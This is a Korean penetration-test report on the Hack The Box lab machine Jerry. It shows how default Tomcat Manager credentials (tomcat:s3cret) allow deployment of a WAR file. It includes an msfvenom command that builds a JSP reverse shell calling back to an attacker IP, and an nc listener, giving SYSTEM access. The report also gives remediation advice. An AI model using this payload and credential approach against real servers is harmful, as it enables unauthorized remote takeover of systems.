---
title: HTB_JERRY_windows
date: 2026-12-06 10:00:00 +0900
categories:
  - HTB
  - Report
tags:
  - windows
  - tomcat
  - war
  - rce
toc: true
---


대상 IP: 10.129.148.53
날짜: 2026.12.06

---

## 1.0 Report – High-Level Summary

HTB_Jerry(10.129.148.53)를 대상으로 모의해킹을 수행하였다. 대상 시스템은 8080번 포트에서 Apache Tomcat 7.0.88이 구동 중이었으며, Tomcat Manager/Host Manager 애플리케이션의 `403 Access Denied` 페이지에 안내되어 있는 설정 예시(`tomcat : s3cret`)가 실제 운영 환경에 그대로 적용되어 있었다. 
해당 자격증명으로 Tomcat Web Application Manager에 인증 성공 후, 리버스 셸이 포함된 WAR 파일을 배포하여 원격 코드 실행에 성공하였다. Tomcat 서비스가 `NT AUTHORITY\SYSTEM` 권한으로 구동되고 있어 별도의 권한 상승 절차 없이 최초 접근과 동시에 시스템 최고 권한을 획득하였으며, `C:\Users\Administrator\Desktop\flags\2 for the price of 1.txt` 파일에서 User/Root 플래그를 모두 확인하였다.

### 1.1 Report – Recommendations

| 취약점                                            | 조치 방안                                                                                                                                                        |
| ---------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Tomcat Manager 기본/예시 자격증명 방치 (`tomcat:s3cret`) | `conf/tomcat-users.xml`의 계정을 고유하고 복잡한 비밀번호로 변경<br>문서/예시에 등장하는 계정명·비밀번호는 운영 환경에 그대로 사용하지 않음 <br>Manager/Host Manager 애플리케이션 접근을 특정 IP 대역으로 제한하거나 외부 접근 자체를 차단 |
| Tomcat 서비스의 과도한 권한(SYSTEM)으로 구동                | Tomcat 서비스 계정을 최소 권한 전용 계정으로 분리 구성 <br>서비스 계정에 대한 권한 최소화 원칙 적용                                                                                               |
| WAR 배포를 통한 임의 코드 실행 가능 구조                      | Manager 애플리케이션의 WAR 배포 기능이 꼭 필요하지 않다면 비활성화 <br>배포 이력 및 Manager 접근에 대한 로깅/모니터링 강화                                                                             |

---

## 2.0 Report – Methodologies

본 평가는 정보 수집(Information Gathering) → 서비스 열거(Service Enumeration) → 침투(Penetration) 순의 표준 방법론에 따라 수행하였다.

### 2.1 Report – Information Gathering

#### Execution

```
#빠른 스캔
nmap -p- --min-rate=5000 -T4 -oN nmap/scan01.txt 10.129.148.53

#정밀 스캔
nmap -sC -sV -p 8080 -oN nmap/scan02.txt 10.129.148.53
```

**명령어 설명**
- `nmap -p- --min-rate=5000 -T4` : 전체 65535개 TCP 포트를 빠른 전송률로 스캔하여 열린 포트를 신속히 파악한다. (`-p-`: 전체 포트, `--min-rate`: 초당 최소 패킷 수, `-T4`: 공격적 타이밍)
- `nmap -sC -sV -p 8080` : 앞서 찾은 열린 포트(8080)에 한해 기본 스크립트(`-sC`)와 서비스 버전 탐지(`-sV`)를 수행한다.

#### Result

![](/assets/img/jerry/01_nmap_scan.png)

#### Analysis

| PORT | STATE | SERVICE | VERSION                             |
| ---- | ----- | ------- | ----------------------------------- |
| 8080 | open  | http    | Apache Tomcat/Coyote JSP engine 1.1 |

> 분석: 열려져 있는 포트가 8080만 존재하며 현재 버전을 확인했다. NSE 스크립트 결과 `http-title: Apache Tomcat/7.0.88`로 정확한 버전까지 확인할 수 있었으며, 단일 포트, 단일 서비스만 개방되어 있어 Tomcat 애플리케이션이 유일한 공격 표면임을 확인하였다.

### 2.2 Report – Service Enumeration

#### Execution

```
burpsuite
```

브라우저 프록시를 Burp로 설정한 뒤 홈페이지, `/manager/html`, `/host-manager/html`, `/manager/status` 경로에 순차적으로 접속하였다.

#### Result

10.129.148.53:8080 접속 화면
![](/assets/img/jerry/02_tomcat_access.png)

각 버튼 별 로그인 창
![](/assets/img/jerry/03_manager_app_access.png)
![](/assets/img/jerry/04_host_manager_access.png)
![](/assets/img/jerry/05_sever_status_access.png)

임의 자격 로그인 실패, 403 페이지 반환
![](/assets/img/jerry/06_admin_admin_success.png)
![](/assets/img/jerry/08_host_manager_403.png)

403 반환 페이지의 예시(tomcat:s3cret)로 로그인 성공
![](/assets/img/jerry/09_access_success.png)
![](/assets/img/jerry/10_access_success_log.png)

#### Analysis

| VERSION | EXPLOIT NAME | CVE | EDB-ID |
| ------- | ------------ | --- | ------ |
| 해당 없음 (CVE 기반 취약점이 아닌 설정/계정 관리 미흡 사례) | — | — | — |

> 분석: 홈페이지는 Apache Tomcat 7.0.88 기본 설치 페이지로 확인되었으며, 우측 메뉴의 Manager App/Host Manager 링크로 이동 시 각각 `/manager/html`, `/host-manager/html`에서 Basic 인증 로그인 창이 표시되었다.
> `admin:1234`으로 접근을 시도한 결과 `/manager/html`에서 403 Access Denied 페이지가 반환되었는데, 이 페이지 본문에 **Tomcat 공식 문서의 설정 예시**가 노출되어 있었다. 
> 해당 예시는 `conf/tomcat-users.xml`에 `manager-gui` 역할을 가진 계정으로 사용자명 `tomcat`, 비밀번호 `s3cret`을 추가하는 방법이었으며, 이 예시 값을 실제로 입력해본 결과 **그대로 로그인에 성공**하였다. `06_admin_admin_success.png`는 초기 임의 자격증명 접근 거부 과정이며, 최종 인증 성공은 `tomcat:s3cret` 조합이다.
> Tomcat Manager는 관리자가 웹 애플리케이션을 배포·관리할 수 있도록 공식적으로 제공하는 기능으로, 유효한 자격증명을 얻은 순간 그 자체로 임의 코드 실행이 가능한 상태가 된다. 따라서 본 대상의 취약점은 특정 CVE에 대응되는 소프트웨어 결함이 아니라, **문서에 공개된 예시 자격증명이 운영 환경에 그대로 적용된 설정 미흡 사례**라고 판단했다. 

### 2.3 Report – Penetration

**Vulnerability Exploited:** 
- Apache Tomcat Manager Default/Documented Credentials (`tomcat:s3cret`, role `manager-gui`) → Arbitrary WAR Deployment

**System Vulnerable:** 
- 10.129.148.53:8080 (Apache Tomcat 7.0.88, Windows Server)

**Vulnerability Explanation:** 
- Tomcat 공식 403 오류 페이지에 노출된 `conf/tomcat-users.xml` 설정 예시(`tomcat`:`s3cret`, `manager-gui` 추가)가 실제 대상 시스템에 그대로 적용되어 있었다. 해당 계정으로 `/manager/html`에 인증하면 Tomcat Web Application Manager의 WAR 배포 기능을 통해 임의의 WAR 파일을 업로드·배포할 수 있으며, 그 안에 JSP 리버스 셸을 포함시켜 원격 코드 실행이 가능하다.

**Privilege Escalation Vulnerability:** 
- 해당 없음 — 대상 시스템에서 Tomcat 서비스가 `NT AUTHORITY\SYSTEM` 권한으로 구동되고 있어, WAR 배포 및 실행과 동시에 별도의 권한 상승 절차 없이 SYSTEM 권한이 확보됨

**Vulnerability Fix:** 
1. 계정을 고유하고 복잡한 비밀번호로 즉시 변경(문서 예시 값 사용 금지)
2. Manager/Host Manager 애플리케이션 외부 접근 제한
3. Tomcat 서비스 계정 권한을 최소 권한 원칙에 따라 분리

**Severity:** Critical (CVSS v3.1 calculator에 근거함, 추정 벡터 AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H → 9.8)
- 공개된 예시 자격증명만으로 인증 없이 시스템 전체 권한까지 획득 가능

#### 초기 침투 (Initial Access)

2.2 단계에서 확보한 `tomcat:s3cret` 자격증명으로 Manager 콘솔에 인증한 뒤, JSP 리버스 셸이 담긴 WAR 파일을 배포·실행하여 셸을 획득한다. Tomcat 서비스가 SYSTEM 권한으로 구동되어 이 시점에 곧바로 최고 권한이 확보된다.

[실패 및 오류]
별도의 실패 및 오류는 없었다.

[성공]
2.2 단계에서 확보한 `tomcat:s3cret` 자격증명으로 곧바로 Manager 콘솔에 인증 성공하였다. 이에 리버스 셸이 포함된 WAR 파일을 제작하였다.

```
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.109 LPORT=4000 -f war > shell.war
```
> 분석: `java/jsp`: JSP(자바 기반 웹) 형태, `shell_reverse_tcp`: 리버스 셸(피해 서버가 공격자에게 먼저 접속을 하는 방식), `LHOST`: Listener(공격자) IP, `LPORT`: Listener(공격자)가 열어둘 접속 포트 `-f war`: 파일 형식을 WAR(자바 웹 어플리케이션 파일)로 지정

shell.war 업로드
![](/assets/img/jerry/13_shell_uploads.png)


```
#리버스 셸 수신을 위한 리스너 실행
nc -lvnp 4000
```
![](/assets/img/jerry/14_shell_connect.png)

> 설명: 리스너 측에 리버스 셸이 즉시 연결되었으며, `whoami` 실행 결과 `nt authority\system`으로 확인되어 **별도의 권한 상승 절차 없이 최초 접근과 동시에 SYSTEM 권한을 획득**하였다. 이는 대상 시스템이 Windows Server(버전 6.3.9600, Windows Server 2012 R2 계열)이며, Tomcat 서비스 자체가 SYSTEM 권한의 Windows 서비스로 등록되어 있었기 때문으로, WAR를 통해 실행되는 JSP 코드 역시 동일한 서비스 권한에서 실행된다.

#### 권한 상승 (Privilege Escalation)

별도의 권한 상승 절차는 필요하지 않았다. Tomcat 서비스가 `NT AUTHORITY\SYSTEM` 권한으로 구동되므로, 초기 침투(WAR 배포→리버스 셸) 시점에 이미 시스템 최고 권한이 확보되었다. 따라서 user/root 플래그 모두 추가 작업 없이 획득하였다.

**Proof:**

![](/assets/img/jerry/15_flags.png)
```
#user, root flag 획득
C:\Users\Administrator\Desktop\flags>type "2 for the price of 1.txt"
<user flag 값>
<root flag 값>
```

> 설명: user, root flag가 `2 for the price of 1.txt`에 모두 있었다.

### 2.4 Report – House Cleaning

본 침투테스트는 User/Root 플래그 확보를 목표로 하였으며, 추가적인 지속성(persistence) 확보나 횡적 이동(lateral movement), 신규 계정 생성은 수행하지 않았다.

---

## Debrief (참고용)

- **취약점 요약**: **Tomcat Manager 기본/문서 예시 자격증명(`tomcat:s3cret`)** 방치를 악용하여 Manager에 인증한 뒤, **악성 WAR(JSP 리버스 셸) 배포로 RCE**를 달성하였다. 
- **공식 문서의 예시가 실제 운영 설정으로 그대로 쓰이는 위험성**: Tomcat 403 오류 페이지에 안내된 설정 예시(`tomcat:s3cret`)를 복사해 운영에 그대로 적용하면, 공개 문서만으로 공격자가 자격증명을 추측 없이 확보할 수 있다.
- **관리 콘솔(Manager) 접근 제어의 중요성**: WAR 배포는 정상 기능이므로, 취약점은 "기능" 자체가 아니라 "누가 그 기능에 접근할 수 있는가"에 있다. 인증만 뚫리면 버전과 무관하게 코드 실행으로 이어진다.
- **서비스 권한 설계의 중요성**: Tomcat 같은 애플리케이션 서비스가 SYSTEM 권한으로 구동되면, 애플리케이션 계층의 단일 취약점(계정 노출)만으로도 OS 전체 권한이 즉시 탈취된다.
- **CVE가 없는 취약점도 Critical일 수 있음**: 본 사례는 특정 CVE에 대응되지 않지만, 공격 난이도(공개 자격증명)와 영향도(SYSTEM 권한 RCE)를 고려하면 CVE 기반 취약점 못지않은 위험도를 가지고 있다고 판단했다.
